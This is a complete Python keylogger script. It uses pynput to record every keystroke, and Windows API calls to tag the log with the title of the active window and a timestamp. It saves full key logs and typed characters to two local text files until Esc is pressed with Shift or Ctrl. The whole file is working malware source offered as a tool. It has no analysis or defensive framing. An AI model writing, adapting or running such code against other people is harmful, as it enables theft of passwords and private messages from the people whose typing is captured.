from pynput import keyboard
import ctypes
import datetime
import os
import time

# Files to store key logs
KEY_FILE = "keylogger.txt"
LETTERS_FILE = "keylogger_letters.txt"

# Track current window for context logging
current_window_title = ""
keys = set()
stop_keylogger = False

# Write all keys (with context)
def write_file(key):
    with open(KEY_FILE, "a", encoding='utf-8') as f:
        f.write(f"{key} ")

# Write only characters (for analysis)
def write_letters_file(key):
    with open(LETTERS_FILE, "a", encoding='utf-8') as f:
        f.write(f"{key}")

# Key press handler
def on_press(key):
    global keys, stop_keylogger, current_window_title
    keys.add(key)

    # Detect window change
    user32 = ctypes.windll.user32
    hwnd = user32.GetForegroundWindow()
    length = user32.GetWindowTextLengthW(hwnd)
    buff = ctypes.create_unicode_buffer(length + 1)
    user32.GetWindowTextW(hwnd, buff, length + 1)
    new_window_title = buff.value

    if new_window_title != current_window_title:
        write_file(f"\n[Window: {new_window_title} - {datetime.datetime.now()}]\n")
        current_window_title = new_window_title

    try:
        if hasattr(key, 'char') and key.char is not None:
            write_file(key.char)
            write_letters_file(key.char)
        elif key in [keyboard.Key.ctrl_l, keyboard.Key.ctrl_r]:
            write_file("Ctrl")
        elif key == keyboard.Key.shift:
            write_file("Shift")
        elif key == keyboard.Key.enter:
            write_file("Enter\n")
        elif key == keyboard.Key.backspace:
            write_file("Backspace")
        elif key == keyboard.Key.tab:
            write_file("Tab")
        elif key == keyboard.Key.space:
            write_file("Space")
            write_letters_file(" ")
        elif key in [keyboard.Key.alt_l, keyboard.Key.alt_r]:
            write_file("Alt")
        elif key == keyboard.Key.caps_lock:
            write_file("CapsLock")
        elif key == keyboard.Key.num_lock:
            write_file("NumLock")
        elif key == keyboard.Key.up:
            write_file("UpArrow")
        elif key == keyboard.Key.down:
            write_file("DownArrow")
        elif key == keyboard.Key.left:
            write_file("LeftArrow")
        elif key == keyboard.Key.right:
            write_file("RightArrow")
        elif key == keyboard.Key.delete:
            write_file("Delete")
        elif key == keyboard.Key.esc:
            write_file("Esc")
            # Detect ANY Shift or Ctrl key pressed
            shift_pressed = any(k in [keyboard.Key.shift, keyboard.Key.shift_l, keyboard.Key.shift_r] for k in keys)
            ctrl_pressed = any(k in [keyboard.Key.ctrl_l, keyboard.Key.ctrl_r] for k in keys)
            if shift_pressed or ctrl_pressed:
                stop_keylogger = True
                return False  # Stop the listener
        elif key in [keyboard.Key.numpad0, keyboard.Key.numpad1, keyboard.Key.numpad2,
                keyboard.Key.numpad3, keyboard.Key.numpad4, keyboard.Key.numpad5,
                keyboard.Key.numpad6, keyboard.Key.numpad7, keyboard.Key.numpad8,
                keyboard.Key.numpad9]:
            num = key.name.replace("numpad", "")
            write_file(f"Numpad{num}")
        else:
            write_file(f"SpecialKey({key})")
    except AttributeError:
        write_file(f"SpecialKey({key})")

# Key release handler
def on_release(key):
    if key in keys:
        keys.remove(key)

# Start the keylogger
listener = keyboard.Listener(on_press=on_press, on_release=on_release)
listener.start()

try:
    print("Keylogger is running. Press ESC to stop.")
    while not stop_keylogger:
        time.sleep(0.5)
finally:
    listener.stop()
    print("Keylogger stopped.")
